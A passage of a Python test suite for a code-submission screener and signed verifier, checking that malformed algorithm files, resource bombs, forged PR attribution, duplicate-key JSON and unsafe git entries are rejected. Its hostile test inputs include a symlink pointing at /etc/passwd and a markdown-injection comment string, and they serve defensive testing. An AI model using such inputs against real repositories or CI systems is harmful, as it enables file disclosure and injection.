            bad_restore = (
                b"#@sbean version=2\n#@kind alg\n#@race N03\n#@spec_version 2\n"
                b"#@case N03-1\n#@parent baseline\nalg n03_bad_restore {\n"
                b"  perm row_order[16] = [0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15];\n"
                b"  schedule s(rows: 16) { visit row_order; restore row_order; }\n}\n"
            )
            res_restore = _verify_payload("N03", 2, "candidate.sbean", bad_restore, case_id="N03-1", pr_num=11)
            self.assertFalse(res_restore["accepted"])
            self.assertEqual(res_restore["rejection_category"], "mathematically_incorrect")

            # 2e. Cyclic O02 cert DAG -> invalid_syntax.
            cyclic_o02 = (
                b"#@sbean version=2\n#@kind alg\n#@race O02\n#@spec_version 1\n"
                b"#@case O02-1\n#@parent baseline\nalg o02_cyc {\n"
                b"  network n(width: 16, top_k: 3) { cmp(0, 1); }\n"
                b"  cert c {\n"
                b"    merge a(left: a, right: a, top_k: 3) { cmp(0, 1); };\n"
                b"    root a;\n  }\n}\n"
            )
            res_cyc = _verify_payload("O02", 1, "candidate.sbean", cyclic_o02, case_id="O02-1", pr_num=12)
            self.assertFalse(res_cyc["accepted"])
            self.assertEqual(res_cyc["rejection_category"], "invalid_syntax")

            # 2f. Mismatched O02 cert vs network -> rejected (invalid_syntax or certificate_mismatch).
            pr1_sbean = (FIXTURES_DIR / "real_prs" / "pr1" / "candidate.sbean").read_text(encoding="utf-8")
            mismatched_o02 = pr1_sbean.replace("cmp(0, 1); cmp(2, 3);", "cmp(0, 2); cmp(1, 3);", 1).encode("utf-8")
            res_mis = _verify_payload("O02", 1, "candidate.sbean", mismatched_o02, case_id="O02-1", pr_num=13)
            self.assertFalse(res_mis["accepted"])
            self.assertIn(res_mis["rejection_category"], ("invalid_syntax", "certificate_mismatch"))

            # 2g. #@kind bound -> fails closed with lower_bound_verifier_disabled.
            bound_sbean = (
                b"#@sbean version=2\n#@kind bound\n#@race O02\n#@spec_version 1\n"
                b"#@case O02-1\n#@parent none\nbound o02_lb {\n"
                b"  strategy exhaustive_finite;\n"
                b'  admissible_space "o02-v1-case1-networks";\n'
                b"  lower_bound 30;\n"
                b'  witness "none";\n}\n'
            )
            res_bound = _verify_payload("O02", 1, "candidate.sbean", bound_sbean, case_id="O02-1", pr_num=14)
            self.assertFalse(res_bound["accepted"])
            self.assertFalse(res_bound["strict_improvement"])
            self.assertEqual(res_bound["rejection_category"], "lower_bound_verifier_disabled")

            # 2h. Resource limit bomb (>4096 wires in O02 network) -> rejected.
            bomb_wires = " ".join(f"cmp({i % 15}, {(i % 15) + 1});" for i in range(4100))
            bomb_sbean = (
                " #@sbean version=2".lstrip() + "\n#@kind alg\n#@race O02\n#@spec_version 1\n"
                "#@case O02-1\n#@parent baseline\nalg o02_bomb {\n"
                f"  network n(width: 16, top_k: 3) {{ {bomb_wires} }}\n"
                "  cert c { leaf l(width: 4, top_k: 3) { cmp(0, 1); }; root l; }\n}\n"
            ).encode("utf-8")
            res_bomb = _verify_payload("O02", 1, "candidate.sbean", bomb_sbean, case_id="O02-1", pr_num=15)
            self.assertFalse(res_bomb["accepted"])
            self.assertIn(res_bomb["rejection_category"], ("resource_limit_exceeded", "invalid_syntax"))

            # 3. Hybrid Ed25519 + NIST FIPS 204 ML-DSA-65 sign/verify using ephemeral test keys.
            openssl_bin = Path("/home/hilbert/miniconda3/envs/racetozero/bin/openssl")
            if not openssl_bin.is_file():
                return
            old_path = os.environ.get("PATH", "")
            os.environ["PATH"] = f"{openssl_bin.parent}:{old_path}"
            try:
                if str(eng_root) not in sys.path:
                    sys.path.insert(0, str(eng_root))
                from transparency import signing as t_signing

                ed_priv, ed_pub = t_signing.generate_keypair(td_path / "k", "ephem-ed", algorithm=t_signing.ALG_ED25519)
                pq_priv, pq_pub = t_signing.generate_keypair(td_path / "k", "ephem-pq", algorithm=t_signing.ALG_ML_DSA_65)
                ephem_kr = td_path / "ephem-keyring.json"
                ephem_kr.write_text(json.dumps({
                    "schema_version": "rtz-keyring-v1",
                    "keys": [
                        {
                            "key_id": "ephem-ed",
                            "algorithm": "Ed25519",
                            "roles": ["verifier"],
                            "status": "active",
                            "public_key_pem": ed_pub.read_text(encoding="utf-8"),
                        },
                        {
                            "key_id": "ephem-pq",
                            "algorithm": "ML-DSA-65",
                            "roles": ["verifier"],
                            "status": "active",
                            "public_key_pem": pq_pub.read_text(encoding="utf-8"),
                        },
                    ],
                }), encoding="utf-8")

                signed = rpv.sign_verification_result(
                    verifier_root=eng_root,
                    verification_result=res_bad,
                    ed25519_key_pem=ed_priv.read_text(encoding="utf-8"),
                    mldsa65_key_pem=pq_priv.read_text(encoding="utf-8"),
                    keyring_path=ephem_kr,
                    ed_key_id="ephem-ed",
                    pq_key_id="ephem-pq",
                    expected_pr_number=8,
                    expected_head_sha="a" * 40,
                    expected_verifier_sha="b" * 40,
                    verify_against_keyring=True,
                )
                self.assertEqual(signed["signature"]["algorithm"], "hybrid-ed25519-ml-dsa-65")
                self.assertEqual(len(signed["signature"]["signatures"]), 2)
                self.assertEqual(
                    {s["algorithm"] for s in signed["signature"]["signatures"]},
                    {"Ed25519", "ML-DSA-65"},
                )
                self.assertEqual(signed["source_kind"], "sbean")
                self.assertIn("submission_id=sub-n03-8", signed["assumptions"])
                self.assertIn("verifier_repo_id=1515109377", signed["assumptions"])
                self.assertIn("rejection_category=invalid_syntax", signed["assumptions"])

                # H-08: pre-signing binding mismatches MUST fail closed BEFORE signing.
                for bad_kw in (
                    {"expected_pr_number": 999},
                    {"expected_head_sha": "c" * 40},
                    {"expected_verifier_sha": "d" * 40},
                ):
                    with self.assertRaises(ValueError):
                        rpv.sign_verification_result(
                            verifier_root=eng_root,
                            verification_result=res_bad,
                            ed25519_key_pem=ed_priv.read_text(encoding="utf-8"),
                            mldsa65_key_pem=pq_priv.read_text(encoding="utf-8"),
                            keyring_path=ephem_kr,
                            ed_key_id="ephem-ed",
                            pq_key_id="ephem-pq",
                            expected_pr_number=bad_kw.get("expected_pr_number", 8),
                            expected_head_sha=bad_kw.get("expected_head_sha", "a" * 40),
                            expected_verifier_sha=bad_kw.get("expected_verifier_sha", "b" * 40),
                            verify_against_keyring=True,
                        )
            finally:
                os.environ["PATH"] = old_path

    def test_h08_pr_resolution_and_l16_strict_json_sanitization(self) -> None:
        import run_pr_verification as rpv

        sha = "1" * 40
        base_pr = {
            "number": 10,
            "created_at": "2026-12-28T20:00:00Z",
            "base": {"ref": "main"},
            "head": {"sha": sha, "ref": "submit/n03-v2-001", "repo": {"full_name": "alice/submissions"}},
        }
        # Exact unique match succeeds.
        self.assertEqual(
            rpv.resolve_workflow_run_pr(
                [base_pr],
                head_sha=sha,
                head_repo="alice/submissions",
                head_branch="submit/n03-v2-001",
            ),
            10,
        )
        # Wrong base, wrong repo, or wrong branch rejected.
        for bad_args in (
            {"base_ref": "other"},
            {"head_repo": "mallory/submissions"},
            {"head_branch": "main"},
        ):
            with self.assertRaises(ValueError):
                rpv.resolve_workflow_run_pr(
                    [base_pr],
                    head_sha=sha,
                    head_repo=bad_args.get("head_repo", "alice/submissions"),
                    head_branch=bad_args.get("head_branch", "submit/n03-v2-001"),
                    base_ref=bad_args.get("base_ref", "main"),
                )
        # Duplicate PRs matching identical tuple fail closed (zero attribution hijack).
        dup_pr = {**base_pr, "number": 11, "created_at": "2026-12-28T20:05:00Z"}
        with self.assertRaises(ValueError):
            rpv.resolve_workflow_run_pr(
                [base_pr, dup_pr],
                head_sha=sha,
                head_repo="alice/submissions",
                head_branch="submit/n03-v2-001",
            )

        # Post-merge workflow_run echo: 0 open PRs, exact merged PR exists -> clean harmless skip.
        merged_pr = {
            **base_pr,
            "number": 42,
            "state": "closed",
            "merged_at": "2026-12-30T19:40:00Z",
            "merge_commit_sha": "2" * 40,
        }
        skip_out = rpv.resolve_workflow_run_pr_or_merged_skip(
            [],
            head_sha=sha,
            head_repo="alice/submissions",
            head_branch="submit/n03-v2-001",
            closed_prs=[merged_pr],
        )
        self.assertEqual(skip_out["status"], "skipped_already_merged")
        self.assertTrue(skip_out["skipped"])
        self.assertFalse(skip_out["pr_is_open"])
        self.assertEqual(skip_out["pr_number"], 42)
        self.assertEqual(skip_out["merge_commit_sha"], "2" * 40)

        # Closed-but-UNMERGED PR must NOT skip (still raises ValueError).
        closed_unmerged = {**base_pr, "number": 43, "state": "closed", "merged_at": None}
        with self.assertRaises(ValueError):
            rpv.resolve_workflow_run_pr_or_merged_skip(
                [],
                head_sha=sha,
                head_repo="alice/submissions",
                head_branch="submit/n03-v2-001",
                closed_prs=[closed_unmerged],
            )

        # Merged PR with mismatched head_sha / branch / repo / base must NOT skip.
        for bad_merged in (
            {**merged_pr, "head": {**merged_pr["head"], "sha": "3" * 40}},
            {**merged_pr, "head": {**merged_pr["head"], "ref": "submit/other"}},
            {**merged_pr, "head": {**merged_pr["head"], "repo": {"full_name": "mallory/submissions"}}},
            {**merged_pr, "base": {"ref": "other"}},
        ):
            with self.assertRaises(ValueError):
                rpv.resolve_workflow_run_pr_or_merged_skip(
                    [],
                    head_sha=sha,
                    head_repo="alice/submissions",
                    head_branch="submit/n03-v2-001",
                    closed_prs=[bad_merged],
                )

        # Duplicate merged PRs matching identical tuple fail closed.
        dup_merged = {**merged_pr, "number": 44, "created_at": "2026-12-28T20:10:00Z"}
        with self.assertRaises(ValueError):
            rpv.resolve_workflow_run_pr_or_merged_skip(
                [],
                head_sha=sha,
                head_repo="alice/submissions",
                head_branch="submit/n03-v2-001",
                closed_prs=[merged_pr, dup_merged],
            )

        # API lookup fallback when repo + token are supplied and closed_prs is None.
        from unittest import mock as _mock
        with _mock.patch.object(
            rpv,
            "fetch_paginated_closed_prs_for_head",
            return_value=[merged_pr],
        ) as mock_fetch:
            api_skip = rpv.resolve_workflow_run_pr_or_merged_skip(
                [],
                head_sha=sha,
                head_repo="alice/submissions",
                head_branch="submit/n03-v2-001",
                repo="race-to-zero/open-algorithm-agents",
                token="fake-token",
            )
            mock_fetch.assert_called_once_with(
                "race-to-zero/open-algorithm-agents",
                "fake-token",
                head_repo="alice/submissions",
                head_branch="submit/n03-v2-001",
            )
            self.assertEqual(api_skip["status"], "skipped_already_merged")
            self.assertEqual(api_skip["pr_number"], 42)

        # L-16: strict JSON rejects duplicate keys, NaN, Infinity.
        for bad_json in (b'{"a":1,"a":2}', b'{"x":NaN}', b'{"x":Infinity}', b'{"x":-Infinity}'):
            with self.assertRaises(ValueError):
                rpv.parse_strict_json_bytes(bad_json, label="test")

        # L-16: PR comment sanitizer strips backticks/CR/LF/control chars and caps <= 240.
        raw_reason = "bad `inject`\r\n### fake\x07 " + ("x" * 300)
        cleaned = rpv.sanitize_comment_text(raw_reason)
        self.assertNotIn("`", cleaned)
        self.assertNotIn("\n", cleaned)
        self.assertNotIn("\r", cleaned)
        self.assertNotIn("\x07", cleaned)
        self.assertLessEqual(len(cleaned), 240)

    def test_pr_api_fails_closed_on_unknown_mode_and_existing_dir(self) -> None:
        import base64
        from unittest import mock

        head_sha = "a" * 40
        base_sha = "b" * 40
        meta_bytes = _json_bytes(_make_metadata(candidate_bytes=self.sbean_bytes))
        files_map = {
            "submissions/M03/v1/sub-test-001/candidate.sbean": self.sbean_bytes,
            "submissions/M03/v1/sub-test-001/metadata.json": meta_bytes,
        }
        blob_shas = {
            "submissions/M03/v1/sub-test-001/candidate.sbean": "1" * 40,
            "submissions/M03/v1/sub-test-001/metadata.json": "2" * 40,
        }
        sha_to_bytes = {blob_shas[p]: raw for p, raw in files_map.items()}

        def _fake_api(*, base_dir_exists: bool, truncated: bool = False, omit_from_tree: bool = False):
            def _handler(url: str, _token: str, **_kw):
                if url.endswith("/pulls/1"):
                    return {
                        "head": {"sha": head_sha},
                        "base": {"sha": base_sha},
                        "changed_files": 2,
                        "user": {"id": 123, "login": "alice"},
                    }
                if "/pulls/1/files" in url:
                    return [{"filename": p, "status": "added"} for p in files_map]
                if f"/git/trees/{head_sha}?recursive=1" in url:
                    if truncated:
                        return {"truncated": True, "tree": []}
                    if omit_from_tree:
                        return {"truncated": False, "tree": []}
                    return {
                        "truncated": False,
                        "tree": [
                            {
                                "path": p,
                                "mode": "100644",
                                "type": "blob",
                                "sha": blob_shas[p],
                                "size": len(raw),
                            }
                            for p, raw in files_map.items()
                        ],
                    }
                if "/git/blobs/" in url:
                    bsha = url.rsplit("/", 1)[-1]
                    raw = sha_to_bytes[bsha]
                    return {
                        "size": len(raw),
                        "encoding": "base64",
                        "content": base64.b64encode(raw).decode("ascii"),
                    }
                if f"ref={base_sha}" in url:
                    if base_dir_exists and "submissions/M03/v1/sub-test-001?" in url:
                        return [{"name": "notes.md", "type": "file"}]
                    raise ValueError("GitHub API HTTP 404 for " + url)
                if f"ref={head_sha}" in url:
                    for p, raw in files_map.items():
                        if p in url:
                            return {
                                "type": "file",
                                "size": len(raw),
                                "encoding": "base64",
                                "content": base64.b64encode(raw).decode("ascii"),
                            }
                raise AssertionError(f"Unexpected URL: {url}")
            return _handler

        # (a) Missing entry in recursive tree MUST fail closed (mode unknown, M-09).
        with mock.patch.object(
            screener, "_github_api_json", side_effect=_fake_api(base_dir_exists=False, omit_from_tree=True)
        ):
            res_unknown, _ = screener.fetch_and_screen_pr_api(
                "race-to-zero/open-algorithm-agents", 1, "tok", expected_head_sha=head_sha
            )
        self.assertFalse(res_unknown.ok)
        self.assertTrue(any("unknown" in e.lower() for e in res_unknown.errors), res_unknown.errors)

        # (b) Truncated recursive tree falls back to _resolve_git_entry_mode; None MUST fail closed.
        with (
            mock.patch.object(screener, "_github_api_json", side_effect=_fake_api(base_dir_exists=False, truncated=True)),
            mock.patch.object(screener, "_resolve_git_entry_mode", return_value=None),
        ):
            res_trunc_unknown, _ = screener.fetch_and_screen_pr_api(
                "race-to-zero/open-algorithm-agents", 1, "tok", expected_head_sha=head_sha
            )
        self.assertFalse(res_trunc_unknown.ok)
        self.assertTrue(any("unknown" in e.lower() for e in res_trunc_unknown.errors), res_trunc_unknown.errors)

        # (c) Adding files into an already-accepted submission dir at base_sha MUST fail closed (M-09).
        with mock.patch.object(screener, "_github_api_json", side_effect=_fake_api(base_dir_exists=True)):
            res_dir, _ = screener.fetch_and_screen_pr_api(
                "race-to-zero/open-algorithm-agents", 1, "tok", expected_head_sha=head_sha
            )
        self.assertFalse(res_dir.ok)
        self.assertTrue(any("already exists" in e.lower() for e in res_dir.errors), res_dir.errors)

        # (d) Positive control: valid mode 100644 and non-existent base dir passes.
        with mock.patch.object(screener, "_github_api_json", side_effect=_fake_api(base_dir_exists=False)):
            res_ok, _ = screener.fetch_and_screen_pr_api(
                "race-to-zero/open-algorithm-agents", 1, "tok", expected_head_sha=head_sha
            )
        self.assertTrue(res_ok.ok, res_ok.errors)

    def test_pr_api_local_base_uses_le_6_calls_and_preserves_security_checks(self) -> None:
        import base64
        import subprocess
        import tempfile
        from unittest import mock

        head_sha = "c" * 40
        with tempfile.TemporaryDirectory() as td:
            repo_dir = Path(td)
            subprocess.run(["git", "-C", str(repo_dir), "init", "-q"], check=True)
            subprocess.run(["git", "-C", str(repo_dir), "config", "user.email", "t@example.com"], check=True)
            subprocess.run(["git", "-C", str(repo_dir), "config", "user.name", "Test"], check=True)
            existing_dir = repo_dir / "submissions" / "M03" / "v1" / "sub-existing"
            existing_dir.mkdir(parents=True)
            (existing_dir / "notes.md").write_text("existing\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(repo_dir), "add", "."], check=True)
            subprocess.run(["git", "-C", str(repo_dir), "commit", "-q", "-m", "base"], check=True)
            base_sha = subprocess.check_output(["git", "-C", str(repo_dir), "rev-parse", "HEAD"], text=True).strip()

            notes_bytes = b"Short factual note.\n"
            meta_bytes = _json_bytes(_make_metadata(candidate_bytes=self.sbean_bytes))
            dup_meta_bytes = (
                '{"schema_version":"rtz-submission-metadata-v1","schema_version":"rtz-submission-metadata-v1",'
                '"race_id":"M03","spec_version":1,"submission_id":"sub-test-001","track":"algorithm",'
                '"candidate_file":"candidate.sbean","candidate_sha256":"' + _sha256(self.sbean_bytes) + '",'
                '"parent_id":"baseline","contract_sha256":null,"authorship_mode":"human",'
                '"unpaid_ack":true,"contribution_consent":true}'
            ).encode("utf-8")

            def _run_case(
                files_spec: list[tuple[str, str, str, bytes]],
                *,
                local_root: Path | None,
                override_base_sha: str | None = None,
            ) -> tuple[screener.ScreenResult, list[str]]:
                calls: list[str] = []
                eff_base = override_base_sha or base_sha
                blob_map = {f"{idx}" * 40: raw for idx, (_p, _m, _t, raw) in enumerate(files_spec, start=1)}
                tree_entries = [
                    {
                        "path": p,
                        "mode": mode,
                        "type": gtype,
                        "sha": f"{idx}" * 40,
                        "size": len(raw),
                    }
                    for idx, (p, mode, gtype, raw) in enumerate(files_spec, start=1)
                ]

                def _handler(url: str, _token: str, **_kw):
                    calls.append(url)
                    if url.endswith("/pulls/42"):
                        return {
                            "head": {"sha": head_sha},
                            "base": {"sha": eff_base},
                            "changed_files": len(files_spec),
                            "user": {"id": 123, "login": "alice"},
                        }
                    if "/pulls/42/files" in url:
                        return [{"filename": p, "status": "added"} for p, _m, _t, _r in files_spec]
                    if f"/git/trees/{head_sha}?recursive=1" in url:
                        return {"truncated": False, "tree": tree_entries}
                    if "/git/blobs/" in url:
                        bsha = url.rsplit("/", 1)[-1]
                        raw = blob_map[bsha]
                        return {
                            "size": len(raw),
                            "encoding": "base64",
                            "content": base64.b64encode(raw).decode("ascii"),
                        }
                    if f"ref={eff_base}" in url:
                        raise ValueError("GitHub API HTTP 404 for " + url)
                    raise AssertionError(f"Unexpected URL: {url}")

                with mock.patch.object(screener, "_github_api_json", side_effect=_handler):
                    res, _ = screener.fetch_and_screen_pr_api(
                        "race-to-zero/open-algorithm-agents",
                        42,
                        "tok",
                        expected_head_sha=head_sha,
                        local_base_root=local_root,
                    )
                return res, calls

            # 1. Valid 3-file PR with matching local base uses <= 6 API calls (exact 6, ZERO /contents calls).
            res_ok, calls_ok = _run_case(
                [
                    ("submissions/M03/v1/sub-test-001/candidate.sbean", "100644", "blob", self.sbean_bytes),
                    ("submissions/M03/v1/sub-test-001/metadata.json", "100644", "blob", meta_bytes),
                    ("submissions/M03/v1/sub-test-001/notes.md", "100644", "blob", notes_bytes),
                ],
                local_root=repo_dir,
            )
            self.assertTrue(res_ok.ok, res_ok.errors)
            self.assertLessEqual(len(calls_ok), 6, calls_ok)
            self.assertFalse(any("/contents/" in u for u in calls_ok), calls_ok)

            # 2. Mismatched local base SHA safely falls back to /contents/...?ref={base_sha} API checks.
            res_fb, calls_fb = _run_case(
                [
                    ("submissions/M03/v1/sub-test-001/candidate.sbean", "100644", "blob", self.sbean_bytes),
                    ("submissions/M03/v1/sub-test-001/metadata.json", "100644", "blob", meta_bytes),
                ],
                local_root=repo_dir,
                override_base_sha="d" * 40,
            )
            self.assertTrue(res_fb.ok, res_fb.errors)
            self.assertTrue(any(f"ref={'d' * 40}" in u for u in calls_fb), calls_fb)

            # 3. Existing dir on disk in matching local base MUST be rejected with 0 /contents calls.
            exist_meta = _json_bytes(_make_metadata(submission_id="sub-existing", candidate_bytes=self.sbean_bytes))
            res_ex, calls_ex = _run_case(
                [
                    ("submissions/M03/v1/sub-existing/candidate.sbean", "100644", "blob", self.sbean_bytes),
                    ("submissions/M03/v1/sub-existing/metadata.json", "100644", "blob", exist_meta),
                ],
                local_root=repo_dir,
            )
            self.assertFalse(res_ex.ok)
            self.assertTrue(any("already exists" in e.lower() for e in res_ex.errors), res_ex.errors)
            self.assertFalse(any("/contents/" in u for u in calls_ex), calls_ex)

            # 4. Symlink (120000), submodule (160000), executable (100755), duplicate keys, and raw plan.json rejected.
            for label, mode, gtype, payload, fname in (
                ("symlink", "120000", "blob", b"/etc/passwd", "candidate.sbean"),
                ("submodule", "160000", "commit", b"", "candidate.sbean"),
                ("exec", "100755", "blob", self.sbean_bytes, "candidate.sbean"),
                ("raw_plan", "100644", "blob", self.plan_bytes, "plan.json"),
            ):
                m_bytes = _json_bytes(_make_metadata(candidate_file=fname, candidate_bytes=payload))
                res_bad, calls_bad = _run_case(
                    [
                        (f"submissions/M03/v1/sub-test-001/{fname}", mode, gtype, payload),
                        ("submissions/M03/v1/sub-test-001/metadata.json", "100644", "blob", m_bytes),
                    ],
                    local_root=repo_dir,
                )
                self.assertFalse(res_bad.ok, f"Expected rejection for {label}")
                if mode in ("120000", "160000", "100755"):
                    self.assertFalse(
                        any("/git/blobs/" + ("1" * 40) in u for u in calls_bad),
                        f"{label} should not download blob",
                    )

            res_dup, _ = _run_case(
                [
                    ("submissions/M03/v1/sub-test-001/candidate.sbean", "100644", "blob", self.sbean_bytes),
                    ("submissions/M03/v1/sub-test-001/metadata.json", "100644", "blob", dup_meta_bytes),
                ],
                local_root=repo_dir,
            )
            self.assertFalse(res_dup.ok)
            self.assertTrue(any("duplicate" in e.lower() for e in res_dup.errors), res_dup.errors)

            # 5. Non-recursive fallback caches commit + tree lookups across 3 files (6 tree calls, not 18).
            walk_calls: list[str] = []
            cache: dict = {}

            def _fake_walk(url: str, _token: str, **_kw):
                walk_calls.append(url)
                if f"/git/commits/{head_sha}" in url:
                    return {"tree": {"sha": "1" * 40}}
                trees = {
                    "1" * 40: [{"path": "submissions", "type": "tree", "sha": "2" * 40}],
                    "2" * 40: [{"path": "M03", "type": "tree", "sha": "3" * 40}],
                    "3" * 40: [{"path": "v1", "type": "tree", "sha": "4" * 40}],
                    "4" * 40: [{"path": "sub-test-001", "type": "tree", "sha": "5" * 40}],
                    "5" * 40: [
                        {"path": "candidate.sbean", "type": "blob", "mode": "100644", "sha": "6" * 40},
                        {"path": "metadata.json", "type": "blob", "mode": "100644", "sha": "7" * 40},
                        {"path": "notes.md", "type": "blob", "mode": "100644", "sha": "8" * 40},
                    ],
                }
                return {"tree": trees[url.rsplit("/", 1)[-1]]}

            with mock.patch.object(screener, "_github_api_json", side_effect=_fake_walk):
                for fn in ("candidate.sbean", "metadata.json", "notes.md"):
                    self.assertEqual(
                        screener._resolve_git_entry_mode(
                            "race-to-zero/open-algorithm-agents",
                            head_sha,
                            f"submissions/M03/v1/sub-test-001/{fn}",
                            "tok",
                            _cache=cache,
                        ),
                        "100644",
                    )
            self.assertEqual(len(walk_calls), 6, walk_calls)


    def test_real_pr1_and_pr2_case_incumbents_and_hybrid_receipt(self) -> None:
        import os
        import tempfile
        import run_pr_verification as rpv

        eng_root = REPO_ROOT.parent / "race-to-zero-engine"
        if not eng_root.is_dir():
            self.skipTest("Sibling race-to-zero-engine checkout unavailable.")

        cases = [
            (
                1,
                "0642beecc6b44194a82e8f4576ee49abdda78f86",
                FIXTURES_DIR / "real_prs" / "pr1",
                "o02-v1-case1-opt-35",
                "O02-1",
                42,
                35,
            ),
            (
                2,
                "ce2d0f2db93e6f1c2b63c194d9a9b4777fcde994",
                FIXTURES_DIR / "real_prs" / "pr2",
                "o02-v1-case2-opt-102",
                "O02-2",
                145,
                102,
            ),
        ]

        with tempfile.TemporaryDirectory(prefix="rtz_real_prs_") as td:
            td_path = Path(td)
            fake_root = td_path / "ver_root"
            (fake_root / "snapshots" / "public").mkdir(parents=True)
            (fake_root / "snapshots" / "public" / "snapshot.json").write_text(
                json.dumps({
                    "intake_paused": False,
                    "open_races": [{
                        "id": "O02",
                        "spec_version": 1,
                        "status": "open",
                        "cases": [
                            {"case_id": "O02-1", "search_space_status": "open"},
                            {"case_id": "O02-2", "search_space_status": "verifier_limited"},
                        ],
                    }],
                    "entries": [],
                }),
                encoding="utf-8",
            )
            for sub in ("checkers", "challenges", "transparency", "security"):
                (fake_root / sub).symlink_to(eng_root / sub)

            openssl_bin = Path("/home/hilbert/miniconda3/envs/racetozero/bin/openssl")
            old_path = os.environ.get("PATH", "")
            if openssl_bin.is_file():
                os.environ["PATH"] = f"{openssl_bin.parent}:{old_path}"
            try:
                ephem_kr = None
                ed_priv = pq_priv = None
                if openssl_bin.is_file():
                    if str(eng_root) not in sys.path:
                        sys.path.insert(0, str(eng_root))
                    from transparency import signing as t_signing

                    ed_priv, ed_pub = t_signing.generate_keypair(td_path / "k", "ephem-ed", algorithm=t_signing.ALG_ED25519)
                    pq_priv, pq_pub = t_signing.generate_keypair(td_path / "k", "ephem-pq", algorithm=t_signing.ALG_ML_DSA_65)
                    ephem_kr = td_path / "ephem-keyring.json"
                    ephem_kr.write_text(json.dumps({
                        "schema_version": "rtz-keyring-v1",
                        "keys": [
                            {
                                "key_id": "ephem-ed",
                                "algorithm": "Ed25519",
                                "roles": ["verifier"],
                                "status": "active",
                                "public_key_pem": ed_pub.read_text(encoding="utf-8"),
                            },
                            {
                                "key_id": "ephem-pq",
                                "algorithm": "ML-DSA-65",
                                "roles": ["verifier"],
                                "status": "active",
                                "public_key_pem": pq_pub.read_text(encoding="utf-8"),
                            },
                        ],
                    }), encoding="utf-8")

                for pr_num, head_sha, fx_dir, sub_id, case_id, exp_base, exp_cost in cases:
                    orig_meta_b = (fx_dir / "metadata.json").read_bytes()
                    plan_b = (fx_dir / "plan.json").read_bytes()
                    sbean_b = (fx_dir / "candidate.sbean").read_bytes()
                    notes_b = (fx_dir / "notes.md").read_bytes()
                    prefix = f"submissions/O02/v1/{sub_id}"

                    # Legacy plan.json PR #1/#2 submissions are now strictly rejected.
                    legacy_screen = screener.screen_pr_files([
                        screener.PRFileEntry(f"{prefix}/metadata.json", content_bytes=orig_meta_b),
                        screener.PRFileEntry(f"{prefix}/plan.json", content_bytes=plan_b),
                        screener.PRFileEntry(f"{prefix}/notes.md", content_bytes=notes_b),
                    ])
                    self.assertFalse(legacy_screen.ok)

                    # Migrated native Safe Bean v2 candidate.sbean passes screening + verification.
                    orig_meta = json.loads(orig_meta_b.decode("utf-8"))
                    migrated_meta = {
                        **orig_meta,
                        "case_id": case_id,
                        "candidate_file": "candidate.sbean",
                        "candidate_sha256": _sha256(sbean_b),
                    }
                    migrated_meta_b = _json_bytes(migrated_meta)
                    mig_dir = td_path / f"mig_pr{pr_num}"
                    mig_dir.mkdir()
                    (mig_dir / "candidate.sbean").write_bytes(sbean_b)
                    (mig_dir / "metadata.json").write_bytes(migrated_meta_b)
                    (mig_dir / "notes.md").write_bytes(notes_b)

                    screen_res = screener.screen_pr_files([
                        screener.PRFileEntry(f"{prefix}/metadata.json", content_bytes=migrated_meta_b),
                        screener.PRFileEntry(f"{prefix}/candidate.sbean", content_bytes=sbean_b),
                        screener.PRFileEntry(f"{prefix}/notes.md", content_bytes=notes_b),
                    ])
                    self.assertTrue(screen_res.ok, screen_res.errors)
                    screen_dict = screen_res.to_dict()
                    self.assertEqual(screen_dict["authorship_mode"], "ai_assisted")
                    self.assertEqual(screen_dict["sbean_version"], 2)
                    self.assertEqual(screen_dict["sbean_kind"], "alg")
                    self.assertEqual(screen_dict["case_id"], case_id)

                    v_res = rpv.run_verify(
                        verifier_root=fake_root,
                        screen_report=screen_dict,
                        candidate_dir=mig_dir,
                        pr_number=pr_num,
                        pr_head_sha=head_sha,
                        verifier_commit_sha="c" * 40,
                        replay_lean=False,
                    )
                    self.assertTrue(v_res["accepted"], v_res)
                    self.assertEqual(v_res["source_kind"], "sbean")
                    self.assertEqual(v_res["verifier_repo_id"], 1515109377)
                    self.assertEqual(
                        v_res["search_space_status"],
                        "open" if case_id == "O02-1" else "verifier_limited",
                    )
                    self.assertRegex(v_res["canonical_sbean_sha256"], r"^[0-9a-f]{64}$")
                    self.assertRegex(v_res["lowered_ir_sha256"], r"^[0-9a-f]{64}$")
                    self.assertIsNone(v_res["rejection_category"])
                    self.assertEqual(v_res["case_id"], case_id)
                    self.assertEqual(v_res["cost"], exp_cost)
                    self.assertEqual(v_res["case_baseline_cost"], exp_base)
                    self.assertNotEqual(v_res["incumbent_cost"], 663)
                    self.assertEqual(v_res["incumbent_cost"], exp_cost)
                    self.assertEqual(v_res["reference_incumbent_cost"], exp_cost)
                    self.assertEqual(v_res["incumbent_source"], "verified_reference")
                    self.assertFalse(v_res["strict_improvement"])
                    self.assertFalse(v_res["all_cases_present"])
                    self.assertEqual(v_res["authorship_mode"], "ai_assisted")
                    self.assertFalse(v_res["matches_reference_plan"])
                    self.assertIn("Ties existing verified_reference incumbent", v_res["reason"])
                    self.assertIn(f"Must achieve < {exp_cost}", v_res["reason"])

                    # Authorship mismatch between screen_report and metadata.json must fail closed.
                    tampered_screen = {**screen_dict, "authorship_mode": "human"}
                    with self.assertRaises(ValueError):
                        rpv.run_verify(
                            verifier_root=fake_root,
                            screen_report=tampered_screen,
                            candidate_dir=mig_dir,
                            pr_number=pr_num,
                            pr_head_sha=head_sha,
                            verifier_commit_sha="c" * 40,
                            replay_lean=False,
                        )

                    if ephem_kr is not None and ed_priv is not None and pq_priv is not None:
                        signed = rpv.sign_verification_result(
                            verifier_root=eng_root,
                            verification_result=v_res,
                            ed25519_key_pem=ed_priv.read_text(encoding="utf-8"),
                            mldsa65_key_pem=pq_priv.read_text(encoding="utf-8"),
                            keyring_path=ephem_kr,
                            ed_key_id="ephem-ed",
                            pq_key_id="ephem-pq",
                            expected_pr_number=pr_num,
                            expected_head_sha=head_sha,
                            expected_verifier_sha="c" * 40,
                            verify_against_keyring=True,
                        )
                        self.assertEqual(signed["signature"]["algorithm"], "hybrid-ed25519-ml-dsa-65")
                        self.assertEqual(signed["source_kind"], "sbean")
                        assumptions = signed["assumptions"]
                        for expected_item in (
                            f"case_id={case_id}",
                            f"case_baseline_cost={exp_base}",
                            "incumbent_source=verified_reference",
                            "all_cases_present=False",
                            "authorship_mode=ai_assisted",
                            "verifier_repo_id=1515109377",
                            f"canonical_sbean_sha256={v_res['canonical_sbean_sha256']}",
                            f"lowered_ir_sha256={v_res['lowered_ir_sha256']}",
                            "rejection_category=None",
                        ):
